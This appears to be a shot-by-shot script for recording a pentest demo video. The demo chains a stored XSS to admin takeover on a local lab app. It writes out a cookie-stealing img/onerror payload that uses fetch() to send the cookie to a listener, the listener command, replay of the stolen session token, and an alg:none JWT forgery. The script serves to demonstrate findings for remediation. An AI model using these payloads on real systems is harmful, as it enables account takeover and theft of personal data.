# Screen-recording script — "Stored XSS → admin account takeover" (2–3 min)

A tight, shot-by-shot script for the exploit-chain video referenced in the report.
Record with OBS Studio, QuickTime (macOS), or `asciinema` (for terminal parts). Aim for
**2–3 minutes**. Keep two browser profiles open: **Attacker** and **Admin**.

> Tip: rehearse once, then record in a single take. Add the captions as on-screen text
> or narrate them.

---

**[0:00–0:15] Title + context**
- Caption: *"Finwise pentest — chaining stored XSS to full admin takeover. Lab target,
  authorised testing only."*
- Show the app home page at `http://127.0.0.1:5000`.

**[0:15–0:35] Attacker registers / logs in (FW-08)**
- In the **Attacker** profile, log in as `bob` / `hunter2` (or self-register).
- Caption: *"A low-privileged user. No admin password needed."*

**[0:35–1:05] Plant the stored XSS (FW-06)**
- Go to **Support**. In the message body paste:
  `<img src=x onerror="fetch('http://127.0.0.1:9000/steal?c='+encodeURIComponent(document.cookie))">`
- (Start a throwaway listener first: `python3 -m http.server 9000` in a terminal, kept
  visible in a corner.)
- Submit. Caption: *"The payload is stored verbatim — no output encoding."*

**[1:05–1:40] Admin triggers it (FW-06 + FW-15)**
- Switch to the **Admin** profile, log in as `admin` / `admin123`, open
  **Admin → Support inbox** (`/admin/support`).
- Cut to the terminal: the `http.server` log shows an incoming
  `GET /steal?c=session_token=...` — the admin's cookie just arrived.
- Caption: *"Opening a support ticket leaks the admin's session token (cookie is not
  HttpOnly, no CSP)."*

**[1:40–2:20] Replay the stolen token (FW-03)**
- Back in the **Attacker** profile, open DevTools → Application → Cookies and set
  `session_token` to the stolen value (or use Burp Repeater with the stolen cookie).
- Refresh `/admin`. The full customer table — names, emails, **SSNs**, balances —
  renders for the attacker.
- Caption: *"Attacker is now admin. Full PII disclosure."*

**[2:20–2:45] The shortcut (FW-02) — optional**
- Show that the same admin access is reachable with **no admin interaction at all**:
  in Burp, swap the cookie for an `alg:none` forged token (`role:admin`) and hit
  `/admin`.
- Caption: *"Or skip the victim entirely: forge an unsigned JWT."*

**[2:45–3:00] Close**
- Caption: *"Root causes: no output encoding, non-HttpOnly cookie, no CSP, client-trusted
  JWT. All fixable with standard controls — see the report."*

---

### Terminal listener snippet (keep on screen)
```bash
# minimal exfil listener for the demo
python3 -m http.server 9000
# incoming:  GET /steal?c=session_token%3D...  <-- the stolen admin cookie
```
